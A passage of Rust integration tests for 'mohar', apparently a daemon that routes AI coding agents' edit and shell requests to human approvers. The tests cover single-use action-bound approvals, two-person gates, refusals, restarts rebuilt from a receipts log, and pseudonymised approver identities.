        (late["overdue"].as_bool(), late["verifier"].as_str()),
        (Some(true), Some("tests"))
    );
    assert_eq!(plan(".github/ci.yml")["overdue"], json!(false));
    let b = json!({"agent": "agent:claude-code/new", "tool": "Edit", "target": "site/a", "args_sha256": SHA});
    assert!(
        post(d.port, "/v1/decide", &b.to_string()).1["remediation"].is_null(),
        "no plan, no field value"
    );
    d.stop();
}

#[test]
fn what_a_person_does_is_a_receipt_and_survives_a_restart() {
    let dir = fresh_log("person");
    let policy = json!({"version": 1,
        "capabilities": {"fs.edit.config": {"risk": "high", "reversible": true, "ceiling": 1}},
        "rules": [{"tools": ["Edit"], "paths": ["site/**"], "capability": "fs.edit.config"}]});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    let worker = "agent:claude-code/site-worker";
    // A serious failure 40 days ago: an overdue plan, one lesson, and that lesson quarantined.
    fail_long_ago(&dir, worker, "fs.edit.config", "site/vercel.json", 40);
    let ask = |port: u16, agent: &str| {
        let b =
            json!({"agent": agent, "tool": "Edit", "target": "site/a.json", "args_sha256": SHA});
        post(port, "/v1/decide", &b.to_string()).1
    };
    let act = |port: u16, body: Value| post(port, "/v1/person", &body.to_string());
    let d = Daemon::start(&dir, &[]);
    assert!(
        d.next_line()
            .is_some_and(|l| l.starts_with("remediation overdue"))
    );
    let before = ask(d.port, worker);
    assert_eq!(
        before["lessons"].as_array().map(Vec::len),
        Some(1),
        "the serious failure's own lesson stays visible"
    );
    assert_eq!(before["remediation"]["overdue"], json!(true));

    // Refused, and nothing written: not a quarantined agent, an unknown lesson, an earlier deadline,
    // a capability with no plan, a malformed act, a pseudonym standing in for a person.
    let other = "agent:claude-code/other";
    let base = json!({"by": "user:reviewer-1", "agent": worker});
    let with = |extra: Value| {
        let mut b = base.clone();
        for (k, v) in extra.as_object().expect("object") {
            b[k] = v.clone();
        }
        b
    };
    assert_eq!(
        act(
            d.port,
            json!({"by": "user:reviewer-1", "agent": other, "act": "release"})
        )
        .0,
        409
    );
    assert_eq!(
        act(
            d.port,
            with(json!({"act": "promote", "lesson": format!("sha256:{SHA}")}))
        )
        .0,
        409
    );
    assert_eq!(
        act(
            d.port,
            with(json!({"act": "extend", "capability": "fs.edit.config", "until": 1}))
        )
        .0,
        409
    );
    assert_eq!(
        act(
            d.port,
            with(
                json!({"act": "extend", "capability": "fs.edit.docs", "until": 4_000_000_000_u64})
            )
        )
        .0,
        409
    );
    for wrong in [
        json!({"act": "release", "capability": "fs.edit.config"}),
        json!({"act": "extend", "capability": "fs.edit.config"}),
        json!({"act": "promote"}),
        json!({"act": "forgive"}),
        json!({"act": "release", "by": format!("hmac-sha256:{SHA}")}),
    ] {
        assert_eq!(act(d.port, with(wrong.clone())).0, 400, "{wrong}");
    }

    // Release, then extend, then promote the lesson to the team.
    assert_eq!(act(d.port, with(json!({"act": "release"}))).0, 200);
    assert_eq!(
        act(d.port, with(json!({"act": "release"}))).0,
        409,
        "nothing left to release"
    );
    let lessons = ask(d.port, worker)["lessons"].clone();
    assert_eq!(
        lessons.as_array().map(Vec::len),
        Some(1),
        "released: {lessons}"
    );
    let until = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .expect("clock")
        .as_secs()
        + 10 * 86_400;
    let extend = with(json!({"act": "extend", "capability": "fs.edit.config", "until": until}));
    assert_eq!(act(d.port, extend).0, 200);
    assert_eq!(ask(d.port, worker)["remediation"]["overdue"], json!(false));
    assert_eq!(
        ask(d.port, other)["lessons"],
        json!([]),
        "not the team's yet"
    );
    let failure = lessons[0]["failure"].as_str().expect("failure").to_string();
    assert_eq!(
        act(d.port, with(json!({"act": "promote", "lesson": failure}))).0,
        200
    );
    assert_eq!(
        ask(d.port, other)["lessons"],
        lessons,
        "promoted to the team"
    );

    // The person decides the lesson was bad after all and withdraws it, from the agent and the team.
    assert_eq!(act(d.port, with(json!({"act": "withdraw"}))).0, 400);
    assert_eq!(
        act(
            d.port,
            with(json!({"act": "withdraw", "lesson": format!("sha256:{SHA}")}))
        )
        .0,
        409,
        "no such lesson"
    );
    assert_eq!(
        act(
            d.port,
            json!({"by": "user:reviewer-1", "agent": other, "act": "withdraw", "lesson": failure})
        )
        .0,
        409,
        "another agent's lesson"
    );
    assert_eq!(
        act(
            d.port,
            with(json!({"act": "withdraw", "lesson": failure, "capability": "fs.edit.docs"}))
        )
        .0,
        409,
        "not the lesson's capability"
    );
    assert_eq!(
        act(d.port, with(json!({"act": "withdraw", "lesson": failure}))).0,
        200
    );
    assert_eq!(ask(d.port, worker)["lessons"], json!([]));
    assert_eq!(ask(d.port, other)["lessons"], json!([]));
    assert_eq!(
        act(d.port, with(json!({"act": "withdraw", "lesson": failure}))).0,
        409,
        "already withdrawn"
    );
    assert_eq!(
        act(d.port, with(json!({"act": "promote", "lesson": failure}))).0,
        409,
        "a withdrawn lesson can't go back to the team"
    );
    d.stop();

    // A restart rebuilds the same state from the receipts, and none of them waits for an outcome.
    let d = Daemon::start(&dir, &[]);
    let after = ask(d.port, worker);
    assert_eq!(after["lessons"], json!([]));
    assert_eq!(after["remediation"]["overdue"], json!(false));
    assert_eq!(ask(d.port, other)["lessons"], json!([]));
    d.stop();
    let log: Vec<Value> = std::fs::read_to_string(dir.join("receipts.jsonl"))
        .expect("log")
        .lines()
        .map(|l| serde_json::from_str::<Value>(l).expect("json"))
        .collect();
    let acts: Vec<&Value> = log.iter().filter(|r| r.get("person").is_some()).collect();
    assert_eq!(acts.len(), 4);
    // Every decide above waits for an outcome; the one written 40 days ago has its outcome. A person
    // receipt is never a decision waiting for one.
    let decisions = log
        .iter()
        .filter(|r| r.get("verification").is_none() && r.get("person").is_none())
        .count();
    assert_eq!(pending_on_start(&dir), decisions - 1);
    for r in &acts {
        assert_eq!(
            (r["action"]["tool"].as_str(), r["decision"]["by"].as_str()),
            (Some("mohar"), Some("human"))
        );
        assert_eq!(r["person"]["by"], "user:reviewer-1");
        assert!(r.get("verification").is_none());
    }
    assert!(verify(&dir).contains("receipts"));
}

/// How many decisions a fresh daemon on `dir` says are waiting for an outcome.
fn pending_on_start(dir: &Path) -> usize {
    let d = Daemon::start(dir, &[]);
    let line = d.next_line().unwrap_or_default();
    d.stop();
    line.strip_prefix("waiting for an outcome: ")
        .and_then(|rest| rest.split(' ').next())
        .and_then(|n| n.parse().ok())
        .unwrap_or(0)
}

/// A project where code edits always need a person: the dev who delegated to the docs agents holds docs
/// edits only, the lead above holds every edit, and one owner answers for the rest.
fn routed_project(name: &str) -> PathBuf {
    let dir = fresh_log(name);
    std::fs::write(dir.join("policy.json"), people_policy().to_string()).expect("policy");
    dir
}

fn people_policy() -> Value {
    json!({"version": 1,
        "capabilities": {
            "fs.edit.docs": {"risk": "medium", "reversible": true, "ceiling": 2},
            "fs.edit.code": {"risk": "medium", "reversible": true, "ceiling": 2},
            "db.migrate": {"risk": "high", "reversible": false, "ceiling": 1}},
        "rules": [
            {"tools": ["Edit"], "paths": ["docs/**"], "capability": "fs.edit.docs"},
            {"tools": ["Edit"], "paths": ["**"], "capability": "fs.edit.code"},
            {"tools": ["Bash"], "commands": ["migrate*"], "capability": "db.migrate"}],
        "people": {
            "owners": ["user:owner-1"],
            "members": {
                "user:dev-1": {"holds": ["fs.edit.docs"], "reports_to": "user:lead-1"},
                "user:lead-1": {"holds": ["fs.edit.*"]}},
            "delegations": [{"agent": "agent:claude-code/docs-*", "from": "user:dev-1"}]}})
}

fn ask_as(port: u16, agent: &str, tool: &str, target: &str, args: &str) -> Value {
    let b = json!({"agent": agent, "tool": tool, "target": target, "args_sha256": args});
    let (status, answer) = post(port, "/v1/decide", &b.to_string());
    assert_eq!(status, 200, "{answer}");
    answer
}

#[test]
fn an_escalation_goes_to_the_delegator_then_up_the_tree_then_to_the_owners() {
    let dir = routed_project("routing");
    let d = Daemon::start(&dir, &[]);
    let docs = "agent:claude-code/docs-writer";
    let cases = [
        (docs, "Edit", "docs/a.md", "user:dev-1", "delegator"),
        (docs, "Edit", "src/a.rs", "user:lead-1", "reporting_tree"),
        (docs, "Bash", "migrate up", "user:owner-1", "owners"),
        (
            "agent:other/1",
            "Edit",
            "docs/a.md",
            "user:owner-1",
            "owners",
        ),
    ];
    for (agent, tool, target, to, via) in cases {
        let a = ask_as(d.port, agent, tool, target, SHA);
        assert_eq!(a["result"], "escalate", "{target}");
        assert_eq!(a["approver"]["to"], json!([to]), "{agent} {target}");
        assert_eq!(a["approver"]["via"], via, "{agent} {target}");
    }
    // A built-in policy names no people, so nobody is routed and the host's own prompt decides.
    let plain = fresh_log("routing-none");
    let p = Daemon::start(&plain, &[]);
    let (_, a) = decide(p.port, "Edit", "src/a.rs", None);
    assert_eq!(a["result"], "escalate");
    assert_eq!(a["approver"], Value::Null);
    // Nobody named means nobody answers through the daemon: the host's prompt had it.
    let body = json!({"receipt_seq": a["receipt_seq"], "by": "user:owner-1", "action_sha256": SHA});
    assert_eq!(post(p.port, "/v1/approve", &body.to_string()).0, 403);
}

#[test]
fn an_approval_is_bound_to_the_exact_action_and_used_once() {
    let dir = routed_project("approve");
    let d = Daemon::start(&dir, &[]);
    let agent = "agent:claude-code/docs-writer";
    let other_args = "d00d".repeat(16);
    let first = ask_as(d.port, agent, "Edit", "src/a.rs", SHA);
    let seq = first["receipt_seq"].as_u64().expect("seq");
    let hash = first["approver"]["action_sha256"]
        .as_str()
        .expect("hash")
        .to_string();
    let approve = |port: u16, body: Value| post(port, "/v1/approve", &body.to_string());
    let body = |by: &str, h: &str| json!({"receipt_seq": seq, "by": by, "action_sha256": h});

    // Refused, and nothing written: the delegator and the owner weren't routed this one; a hash that
    // isn't the escalated action's (the person was shown something else); no such escalation; bad input.
    let before = std::fs::read_to_string(dir.join("receipts.jsonl")).expect("log");
    assert_eq!(approve(d.port, body("user:dev-1", &hash)).0, 403);
    assert_eq!(approve(d.port, body("user:owner-1", &hash)).0, 403);
    assert_eq!(approve(d.port, body("user:lead-1", &other_args)).0, 409);
    assert_eq!(
        approve(
            d.port,
            json!({"receipt_seq": 999, "by": "user:lead-1", "action_sha256": hash})
        )
        .0,
        404
    );
    for wrong in [
        json!({"receipt_seq": seq, "by": "", "action_sha256": hash}),
        json!({"receipt_seq": seq, "by": format!("hmac-sha256:{SHA}"), "action_sha256": hash}),
        json!({"receipt_seq": seq, "by": "user:lead-1", "action_sha256": "ABC"}),
        json!({"receipt_seq": seq, "by": "user:lead-1"}),
        json!({"receipt_seq": seq, "by": "user:lead-1", "action_sha256": hash, "note": "x"}),
    ] {
        assert_eq!(approve(d.port, wrong.clone()).0, 400, "{wrong}");
    }
    assert_eq!(
        std::fs::read_to_string(dir.join("receipts.jsonl")).expect("log"),
        before
    );

    let (status, ok) = approve(d.port, body("user:lead-1", &hash));
    assert_eq!(status, 200, "{ok}");
    assert_eq!(
        approve(d.port, body("user:lead-1", &hash)).0,
        404,
        "the approval closed the escalation"
    );

    // A different action can't run under it: other arguments, another target, another agent.
    for (who, target, args) in [
        (agent, "src/a.rs", other_args.as_str()),
        (agent, "src/b.rs", SHA),
        ("agent:claude-code/docs-other", "src/a.rs", SHA),
    ] {
        let a = ask_as(d.port, who, "Edit", target, args);
        assert_eq!(a["result"], "escalate", "{who} {target} {args}");
    }
    // The exact action runs once, decided by a person, and the next ask needs a new approval.
    let ran = ask_as(d.port, agent, "Edit", "src/a.rs", SHA);
    assert_eq!(ran["result"], "allow");
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/a.rs", SHA)["result"],
        "escalate"
    );
    d.stop();

    let log: Vec<Value> = std::fs::read_to_string(dir.join("receipts.jsonl"))
        .expect("log")
        .lines()
        .map(|l| serde_json::from_str::<Value>(l).expect("json"))
        .collect();
    let approval = log
        .iter()
        .find(|r| r["person"]["act"] == "approve")
        .expect("approve receipt");
    assert_eq!(approval["person"]["by"], "user:lead-1");
    assert_eq!(approval["action"], log[seq as usize]["action"]);
    assert!(approval["person"]["until"].as_u64().is_some());
    let by_person: Vec<&Value> = log
        .iter()
        .filter(|r| r.get("person").is_none() && r["decision"]["by"] == "human")
        .collect();
    assert_eq!(by_person.len(), 1);
    assert_eq!(by_person[0]["decision"]["result"], "allow");
    verify(&dir);
}

#[test]
fn an_unused_approval_survives_a_restart_and_a_used_one_does_not() {
    let dir = routed_project("approve-restart");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let approve_one = |target: &str| {
        let a = ask_as(d.port, agent, "Edit", target, SHA);
        let body = json!({"receipt_seq": a["receipt_seq"], "by": "user:lead-1",
            "action_sha256": a["approver"]["action_sha256"]});
        assert_eq!(post(d.port, "/v1/approve", &body.to_string()).0, 200);
    };
    approve_one("src/used.rs");
    approve_one("src/kept.rs");
    let escalated = ask_as(d.port, agent, "Edit", "src/later.rs", SHA);
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/used.rs", SHA)["result"],
        "allow"
    );
    d.stop();

    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/used.rs", SHA)["result"],
        "escalate"
    );
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/kept.rs", SHA)["result"],
        "allow"
    );
    // The escalate receipt names who was asked, so one from before the restart can still be answered,
    // and only by them.
    let body = |by: &str| {
        json!({"receipt_seq": escalated["receipt_seq"], "by": by,
            "action_sha256": escalated["approver"]["action_sha256"]})
        .to_string()
    };
    assert_eq!(post(d.port, "/v1/approve", &body("user:dev-1")).0, 403);
    assert_eq!(post(d.port, "/v1/approve", &body("user:lead-1")).0, 200);
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/later.rs", SHA)["result"],
        "allow"
    );
}

fn log_of(dir: &Path) -> Vec<Value> {
    std::fs::read_to_string(dir.join("receipts.jsonl"))
        .expect("log")
        .lines()
        .map(|l| serde_json::from_str::<Value>(l).expect("json"))
        .collect()
}

#[test]
fn an_escalate_receipt_names_who_was_asked_and_a_refusal_closes_it() {
    let dir = routed_project("refuse");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let a = ask_as(d.port, agent, "Edit", "src/a.rs", SHA);
    let seq = a["receipt_seq"].as_u64().expect("seq");
    assert_eq!(
        log_of(&dir)[seq as usize]["decision"]["to"],
        json!(["user:lead-1"])
    );
    let body =
        |by: &str, h: &Value| json!({"receipt_seq": seq, "by": by, "action_sha256": h}).to_string();
    let hash = a["approver"]["action_sha256"].clone();
    assert_eq!(
        post(d.port, "/v1/refuse", &body("user:owner-1", &hash)).0,
        403
    );
    assert_eq!(
        post(
            d.port,
            "/v1/refuse",
            &body("user:lead-1", &json!("d00d".repeat(16)))
        )
        .0,
        409
    );
    let (status, r) = post(d.port, "/v1/refuse", &body("user:lead-1", &hash));
    assert_eq!(status, 200, "{r}");
    assert_eq!(r["until"], Value::Null, "a refusal has nothing to expire");
    // Closed: neither answer can follow, and asking again is a new escalation, not an approval.
    assert_eq!(
        post(d.port, "/v1/approve", &body("user:lead-1", &hash)).0,
        404
    );
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/a.rs", SHA)["result"],
        "escalate"
    );
    d.stop();
    let log = log_of(&dir);
    let refusal = &log[seq as usize + 1];
    assert_eq!(
        refusal["person"],
        json!({"act": "refuse", "by": "user:lead-1"})
    );
    assert_eq!(refusal["action"], log[seq as usize]["action"]);
    // After a restart the refused escalation stays closed.
    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        post(d.port, "/v1/approve", &body("user:lead-1", &hash)).0,
        404
    );
    verify(&dir);
}

#[test]
fn in_strict_privacy_mode_approvals_work_and_no_approver_is_in_the_clear() {
    let dir = std::env::temp_dir().join(format!(
        "mohar-daemon-strict-approve-{}",
        std::process::id()
    ));
    let _ = std::fs::remove_dir_all(&dir);
    let ok = Command::new(BIN)
        .arg("--dir")
        .arg(&dir)
        .args(["init", "--strict-privacy"])
        .status()
        .expect("init");
    assert!(ok.success());
    std::fs::write(dir.join("policy.json"), people_policy().to_string()).expect("policy");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let a = ask_as(d.port, agent, "Edit", "src/secret-name.rs", SHA);
    assert_eq!(
        a["approver"]["to"],
        json!(["user:lead-1"]),
        "answers name people in the clear"
    );
    let body = json!({"receipt_seq": a["receipt_seq"], "by": "user:lead-1",
        "action_sha256": a["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/approve", &body.to_string()).0, 200);
    // A person's verdict names its reviewer, and that goes through the pseudonyms too.
    let other = ask_as(d.port, agent, "Edit", "src/other.rs", SHA);
    let verdict = json!({"receipt_seq": other["receipt_seq"], "verifier": "human", "result": "pass",
        "evidence_sha256": SHA, "reviewer": "user:rev-9", "review_secs": 60});
    assert_eq!(post(d.port, "/v1/outcome", &verdict.to_string()).0, 200);
    d.stop();
    let text = std::fs::read_to_string(dir.join("receipts.jsonl")).expect("log");
    for clear in ["user:lead-1", "user:rev-9", "secret-name", "docs-writer"] {
        assert!(!text.contains(clear), "{clear} is in the log");
    }
    // The approver's clear id is kept outside the chain, where it can be erased.
    let ids = std::fs::read_to_string(dir.join("identities.jsonl")).expect("identities");
    assert!(ids.contains("\"user:lead-1\""), "{ids}");
    // The approval, read back from pseudonyms, still matches the action asked for by name.
    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/secret-name.rs", SHA)["result"],
        "allow"
    );
}

#[test]
fn an_approval_never_outweighs_a_gate() {
    let dir = routed_project("approve-gate");
    let mut policy: Value =
        serde_json::from_str(&std::fs::read_to_string(dir.join("policy.json")).expect("read"))
            .expect("json");
    policy["gates"] = json!({"protected_paths": ["src/locked.rs"]});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("write");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let a = ask_as(d.port, agent, "Edit", "src/locked.rs", SHA);
    assert_eq!(a["result"], "deny");
    assert_eq!(a["approver"], Value::Null, "a gate stop is not routed");
    let body = json!({"receipt_seq": a["receipt_seq"], "by": "user:lead-1", "action_sha256": SHA});
    assert_eq!(post(d.port, "/v1/approve", &body.to_string()).0, 404);
}

/// Run `mohar <act> <seq> --by <by>` against a daemon, typing `typed` at the prompt.
fn answer_cli(
    url: &str,
    act: &str,
    seq: &Value,
    by: &str,
    extra: &[&str],
    typed: &str,
) -> (i32, String, String) {
    let mut child = Command::new(BIN)
        .args([act, &seq.to_string(), "--by", by, "--daemon", url])
        .args(extra)
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn");
    child
        .stdin
        .take()
        .expect("stdin")
        .write_all(typed.as_bytes())
        .expect("type");
    let out = child.wait_with_output().expect("wait");
    (
        out.status.code().unwrap_or(-1),
        String::from_utf8_lossy(&out.stdout).into_owned(),
        String::from_utf8_lossy(&out.stderr).into_owned(),
    )
}

#[test]
fn the_approve_and_refuse_commands_show_the_action_and_record_before_answering() {
    let dir = routed_project("answer-cli");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let url = d.url();
    let first = ask_as(d.port, agent, "Edit", "src/a.rs", SHA);
    let seq = &first["receipt_seq"];

    // Shown, then declined at the prompt: nothing is sent.
    let (code, out, _) = answer_cli(&url, "approve", seq, "user:lead-1", &[], "n\n");
    assert_eq!(code, 1);
    assert!(
        out.contains("action   Edit src/a.rs (fs.edit.code)"),
        "{out}"
    );
    assert!(out.contains("asked    user:lead-1"), "{out}");
    assert!(
        out.contains("record   level 0, 0 verified passes, 0 failures"),
        "{out}"
    );
    let hash = first["approver"]["action_sha256"].as_str().expect("hash");
    assert!(out.contains(&format!("hash     sha256:{hash}")), "{out}");
    assert!(out.contains("nothing sent"), "{out}");

    // Someone it wasn't routed to is turned away by the daemon, with its reason.
    let (code, _, err) = answer_cli(&url, "approve", seq, "user:dev-1", &["--yes"], "");
    assert_eq!(code, 1);
    assert!(err.contains("not routed to this person"), "{err}");

    // Confirmed at the prompt: approved, and the exact action runs once.
    let (code, out, _) = answer_cli(&url, "approve", seq, "user:lead-1", &[], "y\n");
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("approved, receipt"), "{out}");
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/a.rs", SHA)["result"],
        "allow"
    );

    // Answered already: the escalation is gone.
    let (code, _, err) = answer_cli(&url, "refuse", seq, "user:lead-1", &["--yes"], "");
    assert_eq!(code, 1);
    assert!(err.contains("no escalated decision"), "{err}");

    // A refusal with --yes needs no prompt and closes a new escalation.
    let second = ask_as(d.port, agent, "Edit", "src/b.rs", SHA);
    let (code, out, _) = answer_cli(
        &url,
        "refuse",
        &second["receipt_seq"],
        "user:lead-1",
        &["--yes"],
        "",
    );
    assert_eq!(code, 0, "{out}");
    assert!(out.contains("refused, receipt"), "{out}");
    assert_eq!(
        post(
            d.port,
            "/v1/escalation",
            &json!({"receipt_seq": second["receipt_seq"]}).to_string()
        )
        .0,
        404
    );
    // Reading an escalation changes nothing in the log.
    let third = ask_as(d.port, agent, "Edit", "src/c.rs", SHA);
    let before = std::fs::read_to_string(dir.join("receipts.jsonl")).expect("log");
    let (status, shown) = post(
        d.port,
        "/v1/escalation",
        &json!({"receipt_seq": third["receipt_seq"]}).to_string(),
    );
    assert_eq!(status, 200);
    assert_eq!(shown["action_sha256"], third["approver"]["action_sha256"]);
    assert_eq!(post(d.port, "/v1/escalation", r#"{"seq": 1}"#).0, 400);
    assert_eq!(
        std::fs::read_to_string(dir.join("receipts.jsonl")).expect("log"),
        before
    );
    d.stop();

    // A daemon that is down is an error, not an answer.
    let (code, _, err) = answer_cli(&url, "approve", seq, "user:lead-1", &["--yes"], "");
    assert_eq!(code, 2, "{err}");
}

fn two_person_project(name: &str) -> PathBuf {
    let dir = fresh_log(name);
    let mut policy = people_policy();
    policy["gates"] = json!({"two_person": ["fs.edit.code"]});
    std::fs::write(dir.join("policy.json"), policy.to_string()).expect("policy");
    dir
}

#[test]
fn a_two_person_capability_runs_only_after_two_different_people_approve() {
    let dir = two_person_project("two-person");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let a = ask_as(d.port, agent, "Edit", "src/a.rs", SHA);
    assert_eq!(a["approver"]["to"], json!(["user:lead-1", "user:owner-1"]));
    let answer = |path: &str, by: &str| {
        let b = json!({"receipt_seq": a["receipt_seq"], "by": by,
            "action_sha256": a["approver"]["action_sha256"]});
        post(d.port, path, &b.to_string()).0
    };
    assert_eq!(answer("/v1/approve", "user:lead-1"), 200);
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/a.rs", SHA)["result"],
        "escalate",
        "one approval of two runs nothing"
    );
    assert_eq!(
        answer("/v1/approve", "user:lead-1"),
        409,
        "the same person twice"
    );
    d.stop();
    // The half-approval survives a restart; the second person completes it.
    let d = Daemon::start(&dir, &[]);
    let b = json!({"receipt_seq": a["receipt_seq"], "by": "user:lead-1",
        "action_sha256": a["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/approve", &b.to_string()).0, 409);
    let b = json!({"receipt_seq": a["receipt_seq"], "by": "user:owner-1",
        "action_sha256": a["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/approve", &b.to_string()).0, 200);
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/a.rs", SHA)["result"],
        "allow"
    );
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/a.rs", SHA)["result"],
        "escalate",
        "used once"
    );

    // A refusal after one approval ends it: a later approval starts from nothing.
    let c = ask_as(d.port, agent, "Edit", "src/c.rs", SHA);
    let answer = |path: &str, by: &str| {
        let b = json!({"receipt_seq": c["receipt_seq"], "by": by,
            "action_sha256": c["approver"]["action_sha256"]});
        post(d.port, path, &b.to_string()).0
    };
    assert_eq!(answer("/v1/approve", "user:lead-1"), 200);
    assert_eq!(answer("/v1/refuse", "user:owner-1"), 200);
    assert_eq!(
        answer("/v1/approve", "user:owner-1"),
        404,
        "closed by the refusal"
    );
    let again = ask_as(d.port, agent, "Edit", "src/c.rs", SHA);
    let b = json!({"receipt_seq": again["receipt_seq"], "by": "user:owner-1",
        "action_sha256": again["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/approve", &b.to_string()).0, 200);
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/c.rs", SHA)["result"],
        "escalate",
        "the refused half-approval doesn't count toward this one"
    );
}

#[test]
fn after_a_serious_failure_the_sponsor_cannot_release_the_agent() {
    let dir = routed_project("sponsor");
    let worker = "agent:claude-code/docs-writer";
    fail_long_ago(&dir, worker, "db.migrate", "migrate up", 2);
    let d = Daemon::start(&dir, &[]);
    let release = |by: &str| {
        let b = json!({"by": by, "agent": worker, "act": "release"});
        post(d.port, "/v1/person", &b.to_string()).0
    };
    assert_eq!(release("user:dev-1"), 403, "the person who delegated to it");
    assert_eq!(release("user:lead-1"), 200, "anyone else asked");
}

#[test]
fn one_person_approving_twice_in_the_log_still_counts_once() {
    use mohar_core::store::FileLog;
    use mohar_core::{Action, Decision, Entry, Person};

    let dir = two_person_project("two-person-replay");
    let agent = "agent:claude-code/docs-writer";
    let d = Daemon::start(&dir, &[]);
    let a = ask_as(d.port, agent, "Edit", "src/a.rs", SHA);
    d.stop();
    // Two approve receipts from the same person, as another writer (or an edited policy) could leave.
    let mut log = FileLog::open(&dir).expect("open");
    let now = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .expect("clock")
        .as_secs();
    for _ in 0..2 {
        log.append(Entry {
            ts: rfc3339(now),
            agent_id: agent.into(),
            action: Action {
                capability: "fs.edit.code".into(),
                tool: "Edit".into(),
                target: "src/a.rs".into(),
                args_sha256: SHA.into(),
            },
            decision: Decision {
                result: "allow".into(),
                level: 0,
                by: "human".into(),
                review: false,
                to: Vec::new(),
            },
            verification: None,
            person: Some(Person {
                act: "approve".into(),
                by: "user:lead-1".into(),
                lesson: None,
                until: Some(now + 3_600),
                wrong: false,
            }),
        })
        .expect("append");
    }
    drop(log);
    let d = Daemon::start(&dir, &[]);
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/a.rs", SHA)["result"],
        "escalate"
    );
    let b = json!({"receipt_seq": a["receipt_seq"], "by": "user:owner-1",
        "action_sha256": a["approver"]["action_sha256"]});
    assert_eq!(post(d.port, "/v1/approve", &b.to_string()).0, 200);
    assert_eq!(
        ask_as(d.port, agent, "Edit", "src/a.rs", SHA)["result"],
        "allow"
    );
}

#[test]
fn a_person_s_accept_counts_only_with_who_reviewed_it_and_enough_time() {
    let ask = |port: u16| {
        let b = json!({"agent": "agent:w/1", "tool": "Edit", "target": "docs/a.md", "args_sha256": SHA});
        post(port, "/v1/decide", &b.to_string()).1["result"].clone()
    };
    for (name, kind, review, earned) in [
        ("human-read", "human", Some(("user:r1", 60)), true),
        ("human-glance", "human", Some(("user:r1", 5)), false),
        ("human-anon", "human", None, false),
    ] {
        let dir = fresh_log(name);
        earn_trust_with(&dir, "agent:w/1", "fs.edit.docs", "docs/a.md", kind, review);
        let d = Daemon::start(&dir, &[]);
        let want = if earned { "allow" } else { "escalate" };
        assert_eq!(ask(d.port), want, "{name}");
    }

    // The daemon takes a person's verdict only with both fields, and only on a human outcome.
    let dir = fresh_log("human-outcome");
    let d = Daemon::start(&dir, &[]);
    let seq = |port: u16| ask_as(port, "agent:w/1", "Edit", "src/a.rs", SHA)["receipt_seq"].clone();
    for (body, status) in [
        (
            json!({"verifier": "human", "result": "pass", "evidence_sha256": SHA}),
            400,
        ),
        (
            json!({"verifier": "human", "result": "pass", "evidence_sha256": SHA, "reviewer": "user:r1"}),
            400,
        ),
        (
            json!({"verifier": "human", "result": "pass", "evidence_sha256": SHA, "reviewer": format!("hmac-sha256:{SHA}"), "review_secs": 60}),
            400,
        ),
        (
            json!({"verifier": "tests", "result": "pass", "evidence_sha256": SHA, "reviewer": "user:r1", "review_secs": 60}),
            400,
        ),
        (
            json!({"verifier": "human", "result": "pass", "evidence_sha256": SHA, "reviewer": "user:r1", "review_secs": 60}),
            200,
        ),
    ] {
        let mut b = body.clone();
        b["receipt_seq"] = seq(d.port);
        assert_eq!(
            post(d.port, "/v1/outcome", &b.to_string()).0,
            status,
            "{body}"
        );
    }
    d.stop();
    let last = log_of(&dir).pop().expect("receipt");
    assert_eq!(last["verification"]["reviewer"], "user:r1");
    assert_eq!(last["verification"]["review_secs"], 60);
    verify(&dir);
}

#[test]
fn a_human_failure_with_no_reviewer_named_teaches_nothing() {
    use mohar_core::store::FileLog;
    use mohar_core::{Action, Decision, Entry, Verification};

    let dir = fresh_log("human-anon-fail");
    let mut log = FileLog::open(&dir).expect("open");
    let action = Action {
        capability: "fs.edit.docs".into(),
        tool: "Edit".into(),
        target: "docs/a.md".into(),
        args_sha256: SHA.into(),
    };
    let decision = Decision {
        result: "escalate".into(),
        level: 0,
        by: "score".into(),
        review: false,
        to: Vec::new(),
    };
    let entry = |verification| Entry {
        ts: rfc3339(
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .expect("clock")
                .as_secs(),
        ),
        agent_id: "agent:w/1".into(),
        action: action.clone(),
        decision: decision.clone(),
        person: None,
        verification,
    };
    let d = log.append(entry(None)).expect("decision");
    log.append(entry(Some(Verification {
        evidence_sha256: SHA.into(),
        kind: "human".into(),
        of: d.seq,
        result: "fail".into(),
        review_secs: None,
        reviewer: None,
    })))
    .expect("outcome");
    drop(log);
    let d = Daemon::start(&dir, &[]);
    let a = ask_as(d.port, "agent:w/1", "Edit", "docs/a.md", SHA);
    assert_eq!(a["lessons"], json!([]), "{a}");
}

/// The routed project with docs edits low risk, and the dev letting their answers be predicted on them
